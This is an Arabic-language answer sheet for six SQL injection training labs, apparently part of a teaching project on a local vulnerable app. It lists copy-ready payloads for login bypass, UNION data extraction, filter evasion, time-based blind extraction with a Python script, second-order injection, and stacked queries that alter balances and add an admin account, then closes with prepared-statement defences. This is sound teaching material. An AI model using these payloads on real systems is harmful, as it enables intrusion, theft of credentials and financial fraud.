# 🎯 ورقة الحلول السريعة - SQL Injection Labs

دليل سريع لحلول جميع المختبرات

---

## 🟢 Lab 1: Classic SQLi (سهل)

### حلول جاهزة للنسخ:

#### ✅ الحل 1: تجاوز المصادقة الأساسي
```
Username: admin'--
Password: أي شيء
```

#### ✅ الحل 2: OR True
```
Username: ' OR '1'='1
Password: ' OR '1'='1
```

#### ✅ الحل 3: UNION لاستخراج كل المستخدمين
```
Username: ' UNION SELECT * FROM users--
Password: أي شيء
```

#### ✅ الحل 4: استخراج البيانات الحساسة
```
Username: ' UNION SELECT * FROM sensitive_data--
Password: أي شيء
```

---

## 🟡 Lab 2: Filtered SQLi (متوسط)

### حلول جاهزة للنسخ:

#### ✅ الحل 1: OR بدون علامات تنصيص
```
Username: admin OR 1=1
Password: أي شيء
```

#### ✅ الحل 2: UNION Attack
```
Username: test UNION SELECT * FROM users
Password: أي شيء
```

#### ✅ الحل 3: استخدام HEX
```
Username: 0x61646d696e OR 1=1
Password: أي شيء
```
*ملاحظة: `0x61646d696e` = "admin" في hex*

#### ✅ الحل 4: استخراج كلمات المرور
```
Username: test UNION SELECT username, password, full_name, email, balance, role FROM users
Password: أي شيء
```

---

## 🟠 Lab 3: Blacklist Bypass (صعب)

### القائمة السوداء المحظورة:
`OR`, `AND`, `SELECT`, `UNION`, `admin`, `'`, `"`, `--`

### حلول جاهزة للنسخ:

#### ✅ الحل 1: استخدام || بدلاً من OR ⭐ (الأسهل)
```
Username: user1
Password: anything' || '1'='1
```

#### ✅ الحل 2: استخدام && بدلاً من AND
```
Username: user1
Password: test' && 1=1 #
```

#### ✅ الحل 3: استخدام # للتعليق بدلاً من --
```
Username: user1' || 1=1 #
Password: أي شيء
```

#### ✅ الحل 4: استخدام LIKE
```
Username: user1
Password: ' || username LIKE '%user%
```

### 💡 نصائح:
- `||` = OR
- `&&` = AND
- `#` = comment
- لا تستخدم admin في username!

---

## 🔴 Lab 4: Time-Based Blind SQLi (صعب)

### فلسفة الهجوم:
- لا توجد نتائج مباشرة
- نعتمد على **وقت الاستجابة**
- إذا > 5 ثوانٍ → الشرط صحيح ✅
- إذا < 1 ثانية → الشرط خاطئ ❌

### حلول جاهزة للنسخ:

#### ✅ الخطوة 1: اختبار الثغرة
```
User ID: 1' AND SLEEP(5)--
```
**النتيجة المتوقعة:** ~5000ms

#### ✅ الخطوة 2: معرفة طول كلمة المرور
```
1' AND IF(LENGTH((SELECT password FROM users WHERE id=1))>5, SLEEP(5), 0)--
1' AND IF(LENGTH((SELECT password FROM users WHERE id=1))>8, SLEEP(5), 0)--
1' AND IF(LENGTH((SELECT password FROM users WHERE id=1))>10, SLEEP(5), 0)--
```
**الطول الصحيح:** 8 حروف (admin123)

#### ✅ الخطوة 3: استخراج الحرف الأول
```
1' AND IF(SUBSTRING((SELECT password FROM users WHERE id=1),1,1)='a', SLEEP(5), 0)--
```
**النتيجة:** تأخير 5 ثوانٍ → الحرف الأول = 'a' ✅

#### ✅ الخطوة 4: استخدام ASCII (أسرع)
```
1' AND IF(ASCII(SUBSTRING((SELECT password FROM users WHERE id=1),1,1))>100, SLEEP(5), 0)--
1' AND IF(ASCII(SUBSTRING((SELECT password FROM users WHERE id=1),1,1))>97, SLEEP(5), 0)--
1' AND IF(ASCII(SUBSTRING((SELECT password FROM users WHERE id=1),1,1))=97, SLEEP(5), 0)--
```

### 🎯 الحل الكامل (الحرف الأول):
```
Position 1: 'a' (ASCII: 97)
Position 2: 'd' (ASCII: 100)
Position 3: 'm' (ASCII: 109)
Position 4: 'i' (ASCII: 105)
Position 5: 'n' (ASCII: 110)
Position 6: '1' (ASCII: 49)
Position 7: '2' (ASCII: 50)
Position 8: '3' (ASCII: 51)
```

**كلمة المرور:** `admin123` ✅

### 📝 سكريبت Python للأتمتة:
```python
import requests
import time

def extract_char(position):
    for ascii_val in range(32, 127):
        payload = f"1' AND IF(ASCII(SUBSTRING((SELECT password FROM users WHERE id=1),{position},1))={ascii_val}, SLEEP(3), 0)--"
        start = time.time()
        requests.post('http://localhost/labs/lab4.php', data={'user_id': payload})
        elapsed = time.time() - start
        if elapsed > 3:
            return chr(ascii_val)
    return None

password = ""
for i in range(1, 20):
    char = extract_char(i)
    if not char:
        break
    password += char
    print(f"Found: {password}")
```

---

## 🟣 Lab 5: Second Order SQLi (خبير)

### فهم الهجوم:
1. **المرحلة 1:** البيانات تُخزن بشكل آمن (مع escape)
2. **المرحلة 2:** البيانات المخزنة تُستخدم بدون escape → الثغرة!

### حلول جاهزة للنسخ:

#### ✅ الحل 1: تجاوز بسيط
**التسجيل:**
```
Username: admin'--
Password: test123
Email: test@test.com
```

**النتيجة عند الدخول:**
- يعرض بيانات admin الأصلي!

#### ✅ الحل 2: UNION Attack
**التسجيل:**
```
Username: test' UNION SELECT * FROM users WHERE '1'='1
Password: anything
Email: test2@test.com
```

**النتيجة عند الدخول:**
- يعرض جميع المستخدمين!

#### ✅ الحل 3: استخراج البيانات الحساسة
**التسجيل:**
```
Username: test' UNION SELECT id, ssn, credit_card, security_question, security_answer, notes, '0' FROM sensitive_data WHERE '1'='1
Password: anything
Email: test3@test.com
```

### 📝 خطوات التنفيذ:
1. اذهب لتبويب "إنشاء حساب جديد"
2. أدخل الـ payload في Username
3. سجل الحساب
4. سجل الدخول
5. شاهد البيانات المسروقة في صفحة الملف الشخصي!

---

## 🔵 Lab 6: Stored Procedure Injection (خبير)

### فهم الثغرة:
```sql
-- الـ Procedure يستخدم CONCAT (ضعيف!)
SET @query = CONCAT('SELECT balance FROM users WHERE username = "', from_user, '"');
```

### حلول جاهزة للنسخ:

#### ✅ الحل 1: تجاوز فحص الرصيد ⭐ (الأسهل)
```
From: user1" OR "1"="1
To: user2
Amount: 999999
```
**النتيجة:** يتجاوز فحص الرصيد ويُنفذ التحويل!

#### ✅ الحل 2: استخراج كلمات المرور
```
From: admin" UNION SELECT password FROM users WHERE username="admin
To: user2
Amount: 100
```

#### ✅ الحل 3: تعديل الأرصدة مباشرة
```
From: user1"; UPDATE users SET balance=999999 WHERE username="user1"--
To: user2
Amount: 1
```

#### ✅ الحل 4: استخراج جميع بيانات المستخدمين
```
From: test" UNION SELECT GROUP_CONCAT(username,':',password) FROM users WHERE "1"="1
To: user2
Amount: 1
```

#### ✅ الحل 5: إنشاء مستخدم جديد (خطير!)
```
From: user1"; INSERT INTO users (username, password, balance, role) VALUES ('hacker','hacked',999999,'admin')--
To: user2
Amount: 1
```

### 💡 نصائح:
- استخدم `"` لإغلاق القيمة في CONCAT
- استخدم `--` للتعليق في نهاية الـ payload
- يمكنك استخدام `;` للفصل بين استعلامات متعددة

---

## 📊 جدول ملخص الحلول السريعة

| Lab | أسرع حل | الحمولة (Payload) | الوقت |
|-----|---------|-------------------|-------|
| Lab 1 | Basic bypass | `admin'--` | 5 ثوانٍ |
| Lab 2 | OR without quotes | `admin OR 1=1` | 10 ثوانٍ |
| Lab 3 | Pipe operator | `user1` / `test' \|\| '1'='1` | 15 ثانية |
| Lab 4 | Time-based | `1' AND SLEEP(5)--` | 5 دقائق |
| Lab 5 | Second order | Register: `admin'--` | دقيقتان |
| Lab 6 | Bypass check | `user1" OR "1"="1` | 10 ثوانٍ |

---

## 🎓 نصائح عامة للنجاح

### ✅ التحضير:
1. افهم كيف يعمل الاستعلام الأصلي
2. حدد نقاط الحقن (username, password, etc.)
3. اختبر الثغرة أولاً بـ payload بسيط

### ✅ أثناء الهجوم:
1. ابدأ بالبسيط ثم انتقل للمعقد
2. راقب رسائل الخطأ (إن وُجدت)
3. جرب بدائل إذا لم ينجح الحل

### ✅ أدوات مساعدة:
- **Burp Suite:** لالتقاط وتعديل الطلبات
- **SQLMap:** للأتمتة الكاملة
- **Browser DevTools:** لمراقبة الاستجابات

---

## 🛡️ الحماية (للمطورين)

### ✅ الحل الصحيح دائماً:
```php
// استخدم Prepared Statements!
$stmt = $conn->prepare("SELECT * FROM users WHERE username = ? AND password = ?");
$stmt->bind_param("ss", $username, $password);
$stmt->execute();
```

### ✅ قواعد ذهبية:
1. **لا تثق أبداً** في مدخلات المستخدم
2. **استخدم Prepared Statements** دائماً
3. **Validate + Sanitize** جميع المدخلات
4. **أخفِ رسائل الخطأ** في production
5. **استخدم Least Privilege** لحسابات DB

---

## 📞 هل تحتاج مساعدة؟

### 🐛 إذا واجهت مشكلة:
1. تأكد من إعداد قاعدة البيانات صحيحاً
2. تحقق من ملف `db.php`
3. راجع الحل المقترح مرة أخرى
4. جرب payload مختلف

### 💬 للدعم:
- افتح Issue على GitHub
- تواصل عبر البريد الإلكتروني
- راجع الـ README الرئيسي

---

**حظاً موفقاً في رحلة التعلم!